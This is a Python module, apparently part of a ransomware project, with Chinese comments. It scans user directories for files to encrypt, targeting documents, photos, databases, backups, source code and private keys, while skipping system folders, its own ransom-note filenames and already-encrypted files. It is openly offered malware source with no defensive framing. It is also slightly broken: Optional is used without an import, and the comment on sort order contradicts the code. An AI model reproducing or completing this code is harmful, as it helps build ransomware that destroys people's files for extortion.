"""scanner.py - 目标文件遍历器

遍历用户目录，按扩展名白名单筛选待加密文档，排除系统目录、自身目录与已加密文件。
支持递归 + 限深，返回 (文件路径, 大小) 列表。
"""
from __future__ import annotations

import os
from typing import List, Tuple, Iterable

# 目标文档扩展名白名单（小写）
DEFAULT_EXTENSIONS = {
    # 文档
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".odt", ".ods",
    ".rtf", ".txt", ".csv", ".md", ".wps", ".et", ".dps",
    # 图片
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tiff", ".webp", ".raw", ".svg",
    # 音视频
    ".mp3", ".mp4", ".wav", ".avi", ".mkv", ".mov", ".flac", ".wma",
    # 压缩 / 数据库 / 备份
    ".zip", ".rar", ".7z", ".tar", ".gz", ".sql", ".db", ".sqlite", ".mdb",
    ".bak", ".backup",
    # 代码与配置
    ".py", ".js", ".html", ".css", ".json", ".xml", ".yaml", ".yml", ".ini",
    ".cfg", ".conf", ".log", ".c", ".cpp", ".java", ".go", ".rs",
    # 密钥与凭证
    ".pem", ".key", ".crt", ".p12", ".pfx",
}

# 目录名黑名单：跳过系统、程序自身、临时目录
DEFAULT_SKIP_DIRS = {
    "windows", "program files", "program files (x86)", "programdata",
    "system32", "syswow64", "boot", "recovery", "$recycle.bin",
    "system volume information", "perflogs", "microsoft", "microsoft shared",
    "node_modules", ".git", "__pycache__", "cryptolocker", "clocker",
    "venv", ".venv", "site-packages", "temp", "tmp",
}

# 文件名前缀黑名单：跳过勒索信自身、样本自身
DEFAULT_SKIP_PREFIXES = {"how_to_decrypt", "readme_", "restore_", "decrypt_"}

MIN_FILE_SIZE = 1          # 跳过空文件
MAX_FILE_SIZE = 512 * 1024 * 1024  # 512 MiB 上限


def _iter_user_dirs() -> List[str]:
    """返回用户级起始目录（家目录 + 常见挂载点）。"""
    roots = []
    home = os.path.expanduser("~")
    if home and os.path.isdir(home):
        roots.append(home)
    # 常见额外根目录
    for d in (r"C:\Users", "/home", "/Users", "/root"):
        if os.path.isdir(d):
            roots.append(d)
    return roots


def should_encrypt(
    path: str,
    extensions: Iterable[str] = DEFAULT_EXTENSIONS,
    skip_dirs: Iterable[str] = DEFAULT_SKIP_DIRS,
    skip_prefixes: Iterable[str] = DEFAULT_SKIP_PREFIXES,
) -> bool:
    """判断单个文件是否应加密。"""
    base = os.path.basename(path)
    ext = os.path.splitext(base)[1].lower()

    if ext not in {e.lower() for e in extensions}:
        return False
    if any(base.lower().startswith(p) for p in skip_prefixes):
        return False

    try:
        size = os.path.getsize(path)
    except OSError:
        return False
    if size < MIN_FILE_SIZE or size > MAX_FILE_SIZE:
        return False

    # 已加密文件跳过
    from . import crypto_engine
    if crypto_engine.is_encrypted(path):
        return False

    return True


def _path_skipped(path: str, skip_dirs: Iterable[str]) -> bool:
    """检查路径任一组成部分是否命中黑名单目录。"""
    parts = [p.lower() for p in path.replace("\\", "/").split("/") if p]
    skip = {s.lower() for s in skip_dirs}
    return any(part in skip for part in parts)


def scan(
    roots: Optional[List[str]] = None,
    extensions: Iterable[str] = DEFAULT_EXTENSIONS,
    skip_dirs: Iterable[str] = DEFAULT_SKIP_DIRS,
    skip_prefixes: Iterable[str] = DEFAULT_SKIP_PREFIXES,
    max_depth: int = 12,
) -> List[Tuple[str, int]]:
    """遍历根目录，返回 [(路径, 大小), ...]，按大小降序（先加密小文件提速）。"""
    if roots is None:
        roots = _iter_user_dirs()

    results: List[Tuple[str, int]] = []

    def walk(directory: str, depth: int) -> None:
        if depth > max_depth:
            return
        try:
            entries = os.scandir(directory)
        except OSError:
            return
        for entry in entries:
            try:
                if entry.is_dir(follow_symlinks=False):
                    name = entry.name.lower()
                    if name in {s.lower() for s in skip_dirs}:
                        continue
                    walk(entry.path, depth + 1)
                elif entry.is_file(follow_symlinks=False):
                    if should_encrypt(entry.path, extensions, skip_dirs, skip_prefixes):
                        results.append((entry.path, entry.stat().st_size))
            except OSError:
                continue

    seen = set()
    for root in roots:
        root = os.path.normpath(root)
        if root in seen:
            continue
        seen.add(root)
        walk(root, 0)

    # 小文件优先，避免大文件阻塞
    results.sort(key=lambda x: x[1])
    return results
